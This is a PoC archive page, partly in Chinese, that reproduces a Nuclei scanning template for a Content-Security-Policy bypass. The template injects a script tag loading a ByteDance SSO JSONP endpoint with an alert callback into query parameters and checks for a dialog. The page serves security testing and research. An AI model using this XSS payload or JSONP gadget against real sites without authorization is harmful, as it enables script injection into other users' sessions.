---
title: 'bytedance-sso-csp-bypass: Content-Security-Policy Bypass - ByteDance SSO'
cve: ''
severity: 中危
type: ''
vendor: ''
product: ByteDance SSO
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bytedance-sso-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/kWa0Us-Pyczj6v0h2iRwZbyiXKvv2WmbJq7INVUQ9jKG_hO0imEbwRsoCU-9hT0-zJNsMYMq_dXp9GfGFBzR1VWjgCp-e5xwG0J1Ut38f3AGaG1QA1FFoYA
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://portswigger.net/research/bypassing-csp-with-policy-injection
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
---

# bytedance-sso-csp-bypass: Content-Security-Policy Bypass - ByteDance SSO

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kWa0Us-Pyczj6v0h2iRwZbyiXKvv2WmbJq7INVUQ9jKG_hO0imEbwRsoCU-9hT0-zJNsMYMq_dXp9GfGFBzR1VWjgCp-e5xwG0J1Ut38f3AGaG1QA1FFoYA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ByteDance SSO
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: bytedance-sso-csp-bypass

info:
  name: Content-Security-Policy Bypass - ByteDance SSO
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,bytedance-sso,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "bytedance.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: bytedance_sso_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://sso.bytedance.com/watermark/?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "bytedance_sso_csp_xss == true"
# digest: 490a004630440220345f01ce7eb4da4d5248204dba0251016c774a82391228dc7547a26e5e7017e5022012fcb04021c7c8cabd1a0ad1be9eff228a1b1919e4706f80ca7f9684b4a29fca:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bytedance-sso-csp-bypass-content-security-policy-bypass-bytedance-sso.yaml`](../../pocs/2025/2025_bytedance-sso-csp-bypass-content-security-policy-bypass-bytedance-sso.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bytedance-sso-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://portswigger.net/research/bypassing-csp-with-policy-injection
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
